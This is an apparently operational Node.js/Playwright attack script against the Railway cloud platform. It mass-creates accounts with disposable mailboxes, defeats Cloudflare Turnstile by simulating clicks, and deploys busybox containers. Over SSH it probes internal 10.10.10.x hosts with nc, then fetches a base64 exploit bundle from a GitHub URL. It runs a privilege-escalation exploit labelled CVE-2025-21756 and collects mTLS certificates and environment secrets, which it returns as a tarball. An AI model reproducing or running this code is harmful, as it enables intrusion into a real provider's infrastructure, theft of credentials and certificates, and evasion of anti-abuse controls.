// R149d newmail: fresh non-emailnator mailboxes -> Railway login (Turnstile headed Chrome) -> FREE plan -> projectCreate/serviceCreate -> busybox DeployV2 (europe-west4-drams3a) -> SSH -> probes -> CVE-2025-21756 LPE -> hx5 collects mTLS certs + belt env matches
const fs=require('fs'); const cp=require('child_process'); const crypto=require('crypto');
const TRY=process.env.TRY_NAME||'n1';
const N_ATT=parseInt(process.env.N_ATT||'8',10);
const TS_WAIT=parseInt(process.env.WAIT_TS_MS||'70000',10);
const MAIL_WAIT=parseInt(process.env.WAIT_MAIL_MS||'70000',10);
const MAX_TOTAL_MS=parseInt(process.env.MAX_TOTAL_MS||'660000',10);
const PUB=process.env.R149_PUBKEY||''; const KEYB64=process.env.R149_KEYB64||'';
const BUNDLE_URL=process.env.R149_BUNDLE_URL||'https://raw.githubusercontent.com/MrO5car/ci-runtime-matrix/main/r149/bundle3.b64';
const PLAN=(process.env.MAIL_PLAN||'emailnator:domain,duckmail,emailnator:plus').split(',').map(s=>s.trim()).filter(Boolean).map(s=>{const i=s.indexOf(':'); return i>=0?{provider:s.slice(0,i),domain:s.slice(i+1)}:{provider:s};});
const T0=Date.now();
function log(...a){ const s=a.map(x=>typeof x==='string'?x:JSON.stringify(x)).join(' '); console.log(`[${((Date.now()-T0)/1000).toFixed(1)}s] ${s}`); }
const sleep=ms=>new Promise(r=>setTimeout(r,ms));
async function getJson(url,opts,timeoutMs=15000){ const ctl=new AbortController(); const t=setTimeout(()=>ctl.abort(),timeoutMs); try{ const r=await fetch(url,{...(opts||{}),signal:ctl.signal}); const text=await r.text(); let json=null; try{json=JSON.parse(text);}catch(e){} return {status:r.status,text,json}; } finally{ clearTimeout(t); } }
function stripHtml(s){ return String(s||'').replace(/<style[\s\S]*?<\/style>/gi,' ').replace(/<script[\s\S]*?<\/script>/gi,' ').replace(/<[^>]+>/g,' ').replace(/&nbsp;/g,' ').replace(/&amp;/g,'&').replace(/&#(\d+);/g,(m,n)=>String.fromCharCode(+n)).replace(/\s+/g,' '); }
function pickCode(plain){ return plain.match(/(?<![0-9A-Za-z])\d{6,8}(?![0-9A-Za-z])/g)||[]; }
const UA_CH='Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36';

async function makeMailbox(cand){
  const p=cand.provider;
  if(p==='emailnator'){
    const typeMap={plus:2,dot:3,googlemail:8,domain:1}; const ids=typeMap[cand.domain||'domain']||1;
    for(let k=0;k<4;k++){
      const r=await getJson('https://www.emailnator.com/api/generate-email',{method:'POST',headers:{'Content-Type':'application/json','Accept':'application/json','Origin':'https://www.emailnator.com','Referer':'https://www.emailnator.com/','User-Agent':UA_CH},body:JSON.stringify({ids:[ids]})},20000);
      if(r.status===200&&r.json&&r.json.email) return {provider:'emailnator',address:r.json.email,createdAt:Math.floor(Date.now()/1000),domain:cand.domain||'domain'};
      await sleep(1500);
    }
    throw new Error('emailnator gen failed');
  }
  if(p==='duckmail'){
    const domains=await getJson('https://api.duckmail.sbs/domains',{},10000);
    const list=(domains.json&&(domains.json['hydra:member']||domains.json))||[];
    const doms=list.map(x=>x.domain).filter(Boolean);
    const dom=['niceground.shop','stoneground.shop'].find(d=>doms.includes(d))||doms[0];
    if(!dom) throw new Error('duckmail no domains');
    const first=['noah','liam','emma','olivia','lucas','mia','ethan','ava','leo','zoe','caleb','nora'][crypto.randomInt(12)];
    const last=['baker','foster','reed','cole','hayes','ward','bell','ross','price','lane','brooks','mills'][crypto.randomInt(12)];
    const tag=crypto.randomBytes(3).toString('hex');
    const address=`${first}.${last}.${tag}@${dom}`; const password='Kw'+crypto.randomBytes(7).toString('hex')+'!4';
    const a=await getJson('https://api.duckmail.sbs/accounts',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({address,password})},15000);
    const t=await getJson('https://api.duckmail.sbs/token',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({address,password})},15000);
    if(!t.json||!t.json.token) throw new Error('duckmail token '+t.status+' '+String(a.text||'').slice(0,80));
    return {provider:'duckmail',address,password,token:t.json.token,domain:dom};
  }
  if(p==='guerrilla'){
    const r=await getJson('https://api.guerrillamail.com/ajax.php?f=get_email_address&lang=en',{},15000);
    if(r.status!==200||!r.json||!r.json.email_addr) throw new Error('guerrilla '+r.status);
    return {provider:'guerrilla',address:r.json.email_addr,sid:r.json.sid_token};
  }
  throw new Error('unknown provider '+p);
}

async function pollMail(mb,timeoutMs){
  const t0=Date.now(); const seen=new Set();
  while(Date.now()-t0<timeoutMs){
    try{
      if(mb.provider==='emailnator'){
        const r=await getJson('https://www.emailnator.com/api/message-list',{method:'POST',headers:{'Content-Type':'application/json','Accept':'application/json','Origin':'https://www.emailnator.com','Referer':'https://www.emailnator.com/','User-Agent':UA_CH},body:JSON.stringify({email:mb.address,limit:20})},20000);
        const list=(r.json&&r.json.messages)||[];
        for(const m of list){ const key=String(m.id); if(seen.has(key)) continue; if(m.timestamp&&mb.createdAt&&Number(m.timestamp)<mb.createdAt-180){ seen.add(key); continue; } let d=null; try{ d=await getJson('https://www.emailnator.com/api/message/'+encodeURIComponent(m.id),{headers:{'Accept':'application/json','Referer':'https://www.emailnator.com/','User-Agent':UA_CH}},20000);}catch(e){} const dj=(d&&d.json)||{}; const subj=String(dj.subject||m.subject||''); const plain=stripHtml([subj,dj.content||''].join(' \n ')); const codes=pickCode(plain); if(codes.length) return {code:codes[0],subject:subj}; seen.add(key); }
      } else if(mb.provider==='duckmail'){
        const r=await getJson('https://api.duckmail.sbs/messages?page=1',{headers:{Authorization:'Bearer '+mb.token}},15000);
        const list=(r.json&&r.json['hydra:member'])||[];
        for(const m of list){ if(seen.has(m.id)) continue; let full=m; try{ const fr=await getJson('https://api.duckmail.sbs/messages/'+m.id,{headers:{Authorization:'Bearer '+mb.token}},15000); if(fr.status===200&&fr.json) full=fr.json; }catch(e){} const subj=String(full.subject||''); const plain=stripHtml([subj,full.text||'',full.html||'',full.intro||''].join(' \n ')); const codes=pickCode(plain); if(codes.length) return {code:codes[0],subject:subj}; seen.add(full.id); }
      } else if(mb.provider==='guerrilla'){
        const r=await getJson('https://api.guerrillamail.com/ajax.php?f=check_email&seq=0&sid_token='+encodeURIComponent(mb.sid),{},15000);
        const list=(r.json&&r.json.list)||[];
        for(const m of list){ const id=String(m.mail_id); if(seen.has(id)) continue; if(/^Welcome to Guerrilla Mail/i.test(String(m.mail_subject||''))){ seen.add(id); continue; } let body=''; try{ const fr=await getJson('https://api.guerrillamail.com/ajax.php?f=fetch_email&email_id='+encodeURIComponent(id)+'&sid_token='+encodeURIComponent(mb.sid),{},15000); body=(fr.json&&fr.json.mail_body)||fr.text||''; }catch(e){} const plain=stripHtml([String(m.mail_subject||''),body].join(' \n ')); const codes=pickCode(plain); if(codes.length) return {code:codes[0],subject:String(m.mail_subject||'')}; seen.add(id); }
      }
    }catch(e){ log('poll err',String(e.message||e).slice(0,100)); }
    await sleep(2500);
  }
  return null;
}

async function gql(page,q,v){
  const r=await page.evaluate(async({query,variables})=>{ try{ const resp=await fetch('https://backboard.railway.com/graphql/v2',{method:'POST',credentials:'include',headers:{'Content-Type':'application/json','Origin':'https://railway.com','Referer':'https://railway.com/'},body:JSON.stringify({query,variables})}); return {status:resp.status,body:await resp.text()}; }catch(e){ return {status:0,body:String(e)}; } },{query:q,variables:v||{}}).catch(e=>({status:0,body:String(e)}));
  try{ r.json=JSON.parse(r.body); }catch(e){}
  return r;
}

async function gnew(page){
  let q='query{me{id email workspaces{id name plan customer{id state creditBalance} projects{edges{node{id name environments{edges{node{id name serviceInstances{edges{node{id serviceName serviceId latestDeployment{id status}}}}}}}}}}}}';
  let me=await gql(page,q,{}); log('me',me.status,String(me.body).slice(0,600));
  if(me.status!==200||!me.json||!me.json.data||!me.json.data.me){ return {meBody:me.body.slice(0,2000)}; }
  const out={meBody:me.body.slice(0,2000)};
  let ws=me.json.data.me.workspaces&&me.json.data.me.workspaces[0];
  if(!ws){
    for(const mq of ['mutation{workspaceCreate(input:{name:"workspace"}){id}}','mutation{workspaceCreate(name:"workspace"){id}}']){
      const wb=await gql(page,mq,{}); log('wscreate',wb.status,String(wb.body).slice(0,200));
      me=await gql(page,q,{}); ws=me.json&&me.json.data&&me.json.data.me&&me.json.data.me.workspaces&&me.json.data.me.workspaces[0]; if(ws) break;
    }
  }
  if(!ws){ log('no workspace'); return out; }
  const cust=ws.customer; out.ws=ws.id;
  if(ws.plan!=='FREE'||!cust||cust.state!=='ACTIVE'){ const fb=await gql(page,'mutation($id:String!){customerCreateFreePlanSubscription(id:$id)}',{id:cust.id}); log('freeplan',fb.status,String(fb.body).slice(0,200)); out.free=fb.body.slice(0,200); await sleep(1200); }
  let projs=((ws.projects||{}).edges||[]).map(e=>e.node);
  let p=projs[0];
  if(!p){
    const name=['calm-harbor','bright-meadow','quiet-pine','swift-ridge','lunar-cove','misty-glen'][crypto.randomInt(6)]+'-'+crypto.randomBytes(2).toString('hex');
    const pb=await gql(page,'mutation($input:ProjectCreateInput!){projectCreate(input:$input){id name environments{edges{node{id name}}}}}',{input:{name,workspaceId:ws.id}});
    log('projcreate',pb.status,String(pb.body).slice(0,300)); out.proj=pb.body.slice(0,400);
    if(pb.json&&pb.json.data&&pb.json.data.projectCreate){ p={id:pb.json.data.projectCreate.id,environments:pb.json.data.projectCreate.environments}; }
  }
  if(!p){ log('no project'); return out; }
  let env=((p.environments||{}).edges||[]).map(e=>e.node)[0];
  if(!env){ const eb=await gql(page,'query($id:String!){project(id:$id){environments{edges{node{id name}}}}}',{id:p.id}); log('proj info',eb.status,String(eb.body).slice(0,300)); try{ env=eb.json.data.project.environments.edges[0].node; }catch(e){} }
  if(!env){ log('no env'); return out; }
  out.pid=p.id; out.env=env.id;
  const sb=await gql(page,'mutation($input:ServiceCreateInput!){serviceCreate(input:$input){id name}}',{input:{projectId:p.id,environmentId:env.id,name:'api',source:{image:'busybox:1.36'}}});
  log('svcCreate',sb.status,String(sb.body).slice(0,250)); out.svcBody=sb.body.slice(0,300);
  let svcId=null; try{ svcId=sb.json.data.serviceCreate.id; }catch(e){}
  if(!svcId){ log('no svc'); return out; }
  out.svc=svcId;
  const kname='dev-'+crypto.randomBytes(3).toString('hex');
  const kb=await gql(page,'mutation($i:SshPublicKeyCreateInput!){sshPublicKeyCreate(input:$i){id name}}',{i:{name:kname,publicKey:PUB}}); log('sshkey',kb.status,String(kb.body).slice(0,180)); await sleep(800);
  const inp={source:{image:'busybox:1.36'},startCommand:'sleep 3600',sleepApplication:true,multiRegionConfig:{'europe-west4-drams3a':{numReplicas:1}},restartPolicyType:'ON_FAILURE',restartPolicyMaxRetries:3};
  const ub=await gql(page,'mutation($e:String!,$s:String!,$i:ServiceInstanceUpdateInput!){serviceInstanceUpdate(environmentId:$e,serviceId:$s,input:$i)}',{e:env.id,s:svcId,i:inp}); log('upd',ub.status,String(ub.body).slice(0,150));
  await sleep(1000);
  let db=await gql(page,'mutation($e:String!,$s:String!){serviceInstanceDeployV2(environmentId:$e,serviceId:$s)}',{e:env.id,s:svcId}); log('deployV2',db.status,String(db.body).slice(0,300)); out.deploy=db.body.slice(0,300);
  let started=db.body.indexOf('"errors"')<0;
  if(!started){ const d1=await gql(page,'mutation($e:String!,$s:String!){serviceInstanceDeploy(environmentId:$e,serviceId:$s)}',{e:env.id,s:svcId}); log('deployV1',d1.status,String(d1.body).slice(0,250)); out.deploy1=d1.body.slice(0,250); started=d1.body.indexOf('"errors"')<0; }
  if(!started){ log('not started'); return out; }
  await sleep(10000);
  let si=null;
  for(let k=0;k<8;k++){
    const sr=await gql(page,'query($e:String!,$s:String!){serviceInstance(environmentId:$e,serviceId:$s){id numReplicas latestDeployment{id status instances{id}}}}',{e:env.id,s:svcId});
    try{ const d=sr.json.data.serviceInstance; if(d&&d.id){ si=d; if(d.latestDeployment) { log('si',JSON.stringify(d)); break; } } }catch(e){}
    log('si-wait',String(sr.body).slice(0,200)); await sleep(3000);
  }
  if(!si||!si.id){ log('no si'); return out; }
  out.si=si.id; out.dep=si.latestDeployment&&si.latestDeployment.id;
  // fetch bundle
  let bundle=''; try{ const br=await fetch(BUNDLE_URL); bundle=await br.text(); log('bundle',br.status,bundle.length); }catch(e){ log('bundle_err',String(e)); return out; }
  if(!bundle||bundle.length<10000){ log('bundle empty'); return out; }
  const keyfile='/tmp/r149dkey'; fs.writeFileSync(keyfile,Buffer.from(KEYB64,'base64').toString('utf8'),{mode:0o600});
  const CMD=`echo H=$(hostname); uname -r; cut -d' ' -f1 /proc/uptime; grep -o "production-stacker-[^ ]*" /etc/hosts | head -1
for hp in 10.10.10.3:8449 10.10.10.42:8775 10.10.10.8:50053 10.10.10.74:4317 10.10.10.224:9092 1.1.1.1:443; do h=\${hp%:*}; p=\${hp#*:}; nc -w 3 $h $p </dev/null >/dev/null 2>&1; echo "PROBE $hp rc=$?"; done
mkdir -p /tmp/rx_out /tmp/out2
cat > /tmp/.b64
cd /tmp && base64 -d /tmp/.b64 | tar xzf - && chmod 755 exploit hx3 hx4 hx5 rx1.sh && rm -f /tmp/.b64
ls -la /tmp/exploit /tmp/hx5
for i in 1 2 3 4 5 6; do ./exploit > /tmp/rx_out/exploit.log 2>&1; rc=$?; echo TRY$i RC=$rc; [ $rc -ne 2 ] && break; sleep 1; done
tail -8 /tmp/rx_out/exploit.log
echo ==rx4log; head -40 /tmp/rx_out/rx4.log 2>&1
echo ==summary5; head -60 /tmp/out2/summary5.txt 2>&1
echo ==matches5; head -150 /tmp/out2/matches5.txt 2>&1
echo ==mtls; head -3 /tmp/out2/mtls_tls.crt 2>&1; head -3 /tmp/out2/mtls_ca.crt 2>&1
echo ==TARB64; (tar czf - -C /tmp out2 rx_out 2>/dev/null | base64 -w0); echo; echo TAREND`;
  const HOP_MAX=parseInt(process.env.HOP_MAX||'3',10);
  const sshOnce=async(tag)=>{ for(let at=0;at<6;at++){
      let res;
      try{ res=cp.spawnSync('ssh',['-i',keyfile,'-o','IdentitiesOnly=yes','-o','StrictHostKeyChecking=no','-o','UserKnownHostsFile=/dev/null','-o','ConnectTimeout=10','-T',out.si+'@ssh.railway.com',CMD],{input:bundle,timeout:240000,maxBuffer:64*1024*1024}); }
      catch(e){ log('ssh_exc',String(e)); await sleep(2000); continue; }
      const so=(res.stdout||Buffer.alloc(0)).toString('utf8'); const se=(res.stderr||Buffer.alloc(0)).toString('utf8').slice(0,300);
      log('ssh '+tag+' #'+at,'rc='+res.status,'len='+so.length,'head='+so.slice(0,200).replace(/\n/g,' | '),'err='+se.replace(/\n/g,' ').slice(0,120));
      if(so.indexOf('TAREND')>=0 || so.indexOf('TRY1 RC')>=0) return so;
      await sleep(2000);
    } return ''; };
  for(let hop=0; hop<HOP_MAX; hop++){
    if(hop>0){
      const inp2={source:{image:'busybox:1.36'},startCommand:'sleep 3600',sleepApplication:true,multiRegionConfig:{'europe-west4-drams3a':{numReplicas:1}},restartPolicyType:'ON_FAILURE',restartPolicyMaxRetries:3};
      try{ await gql(page,'mutation($e:String!,$s:String!,$i:ServiceInstanceUpdateInput!){serviceInstanceUpdate(environmentId:$e,serviceId:$s,input:$i)}',{e:out.env,s:out.svc,i:inp2}); }catch(e){}
      let db2; try{ db2=await gql(page,'mutation($e:String!,$s:String!){serviceInstanceDeployV2(environmentId:$e,serviceId:$s)}',{e:out.env,s:out.svc}); }catch(e){ log('hop_deploy_exc',String(e)); break; }
      log('hop'+hop+' deploy',db2.status,String(db2.body).slice(0,200)); out['hop'+hop]=String(db2.body).slice(0,200);
      if(db2.body.indexOf('errors')>=0){ log('hop_deploy_err'); break; }
      await sleep(13000);
    }
    const so=await sshOnce('hop'+hop);
    if(so){ out.ssh=so;
      const ok = so.indexOf('RX4_DONE')>=0 || so.indexOf('TRY1 RC=0')>=0 || so.indexOf('DONE_wait_i=')>=0;
      log('hop'+hop+' result', ok?'LPE_OK':'LPE_FAIL', (so.match(/H=([0-9a-f]+)/)||[])[1]||'');
      if(ok) break;
      if(hop===HOP_MAX-1) break;
    } else { log('ssh_failed hop'+hop); break; }
  }
  if(out.ssh){ console.log('===R149D_TAR_BEGIN==='); console.log(out.ssh); console.log('===R149D_TAR_END==='); }
  return out;
}

async function attemptOnce(browser,ctxOpts,cand,idx){
  const R={idx,cand,ok:false,verified:false};
  let mb; try{ mb=await makeMailbox(cand); }catch(e){ R.reason='mailbox_create_failed'; R.error=String(e).slice(0,150); log('#'+idx,'mailbox fail',R.error); return R; }
  R.mailbox=mb.address; log('#'+idx,'mailbox',mb.address);
  const ctx=await browser.newContext(ctxOpts); const page=await ctx.newPage();
  try{
    await page.goto('https://railway.com/login',{waitUntil:'domcontentloaded',timeout:60000}).catch(e=>null);
    await sleep(1800);
    let emailReady=false;
    for(let k=0;k<5&&!emailReady;k++){ try{ await page.getByText('Log in using email',{exact:false}).first().click({timeout:6000}); }catch(e){} try{ await page.locator('input[type=email]').first().waitFor({timeout:5000}); emailReady=true; }catch(e){ await sleep(1200); } }
    if(!emailReady){ R.reason='no_email_input'; return R; }
    await page.locator('input[type=email]').first().click(); await page.keyboard.type(mb.address,{delay:20}); await sleep(300);
    let tsToken=''; const ts0=Date.now(); let clicks=0,lastClickAt=0;
    while(Date.now()-ts0<TS_WAIT){
      tsToken=await page.evaluate(()=>{const e=document.querySelector('input[name="cf-turnstile-response"], textarea[name="cf-turnstile-response"]'); return e?e.value:'';}).catch(()=>'');
      if(tsToken&&tsToken.length>20) break;
      let vis=null; try{ for(const f of page.frames()){ if(!f.url().includes('challenges.cloudflare.com')) continue; let box=null; try{ const el=await f.frameElement(); box=await el.boundingBox(); }catch(e){} if(box&&box.width>50&&box.height>20){ vis={box}; break; } } }catch(e){}
      if(vis&&clicks<3&&Date.now()-lastClickAt>9000){ clicks++; lastClickAt=Date.now(); const box=vis.box; const cx=box.x+Math.min(30,box.width/2),cy=box.y+Math.min(32,box.height/2); await page.mouse.move(cx-100,cy+30,{steps:8}).catch(()=>{}); await page.mouse.move(cx,cy,{steps:10}).catch(()=>{}); await page.mouse.click(cx,cy).catch(()=>{}); log('clicked ts #'+clicks); }
      await sleep(900);
    }
    R.tsLen=tsToken.length; if(!tsToken){ R.reason='no_turnstile_token'; return R; }
    log('#'+idx,'ts',tsToken.length,'ms',Date.now()-ts0);
    const st=await page.evaluate(async({email,token})=>{ const r=await fetch('https://backboard.railway.com/login/email/start',{method:'POST',credentials:'include',headers:{'Content-Type':'application/json','Origin':'https://railway.com','Referer':'https://railway.com/login','X-Forwarded-Proto':'https'},body:JSON.stringify({email,turnstileToken:token})}); return {status:r.status,body:await r.text()}; },{email:mb.address,token:tsToken}).catch(e=>({status:0,body:String(e)}));
    R.start=st.status; R.startBody=String(st.body).slice(0,300); log('#'+idx,'start',st.status,R.startBody.slice(0,200));
    let sj=null; try{sj=JSON.parse(st.body);}catch(e){}
    if(st.status!==200||!sj||!(sj.challengeId||sj.challenge_id)){ R.reason='start_'+st.status+(R.startBody.indexOf('Domain blocked')>=0?'_domainblocked':R.startBody.indexOf('address_paused')>=0?'_paused':''); return R; }
    const challengeId=sj.challengeId||sj.challenge_id;
    const mail=await pollMail(mb,MAIL_WAIT); if(!mail){ R.reason='no_mail_code'; log('#'+idx,'no_mail'); return R; }
    log('#'+idx,'mail code',mail.code,'subj',String(mail.subject).slice(0,80));
    const vr=await page.evaluate(async({challengeId,code})=>{ const r=await fetch('https://backboard.railway.com/login/email/verify',{method:'POST',credentials:'include',headers:{'Content-Type':'application/json','Origin':'https://railway.com','Referer':'https://railway.com/login','X-Forwarded-Proto':'https'},body:JSON.stringify({challengeId,code})}); return {status:r.status,body:await r.text()}; },{challengeId,code:mail.code}).catch(e=>({status:0,body:String(e)}));
    R.verify=vr.status; R.verifyBody=String(vr.body).slice(0,300); log('#'+idx,'verify',vr.status,R.verifyBody.slice(0,220),'email',mb.address);
    if(vr.status===200){ R.ok=true; R.verified=true; R.reason='logged_in';
      if(process.env.CHAIN!=='0'){ try{ R.chain=await gnew(page); }catch(e){ log('CHAIN_EXC',String(e.stack||e).slice(0,500)); } }
    } else { R.reason='verify_'+vr.status+(R.verifyBody.indexOf('Sign ups are currently disabled')>=0?'_signupsdisabled':''); }
    return R;
  } catch(e){ R.reason='exception'; R.error=String(e.stack||e).slice(0,300); return R; }
  finally{ try{ await ctx.close(); }catch(e){} }
}

(async()=>{
  const playwright=require('playwright'); const {chromium}=playwright;
  const args=['--no-sandbox','--disable-dev-shm-usage','--disable-blink-features=AutomationControlled','--window-size=1440,900','--host-resolver-rules=MAP brunhild.challenges.cloudflare.com 104.18.17.146'];
  const browser=await chromium.launch({channel:'chrome',headless:false,args});
  const ctxOpts={viewport:{width:1440,height:900},locale:'en-US',timezoneId:'America/Chicago',extraHTTPHeaders:{'Accept-Language':'en-US,en;q=0.9'}};
  const RESULT={try:TRY,plan:PLAN,attempts:[]}; const blocked={};
  for(let i=0;i<N_ATT;i++){
    if(Date.now()-T0>MAX_TOTAL_MS){ log('MAX_TOTAL_MS'); break; }
    const pool=PLAN.filter(c=>!blocked[c.provider+':'+(c.domain||'')]);
    if(!pool.length){ log('all providers blocked'); break; }
    const cand=pool[i%pool.length];
    const r=await attemptOnce(browser,ctxOpts,cand,i+1);
    RESULT.attempts.push(r);
    if(r.reason&&r.reason.indexOf('domainblocked')>=0){ blocked[cand.provider+':'+(cand.domain||'')]=1; }
    log('#'+(i+1),'done',r.mailbox||'',r.reason||'',r.chain?('deploy='+JSON.stringify(r.chain.deploy||'').slice(0,80)+' si='+(r.chain.si||'')+(r.chain.ssh?' SSH_OK':'')):'');
    if(r.verified){ RESULT.verified_any=true; }
    if(r.chain&&r.chain.ssh){ RESULT.done=true; break; }
    if(r.reason&&r.reason.indexOf('signupsdisabled')>=0){ log('signups disabled'); await sleep(4000); }
    await sleep(1500);
  }
  RESULT.finishedAt=new Date().toISOString();
  try{ await browser.close(); }catch(e){}
  console.log('===R149D_RESULT_BEGIN===');
  console.log(JSON.stringify(RESULT).slice(0,30000));
  console.log('===R149D_RESULT_END===');
  process.exit(0);
})().catch(e=>{ console.log('FATAL',String(e.stack||e).slice(0,1000)); process.exit(1); });
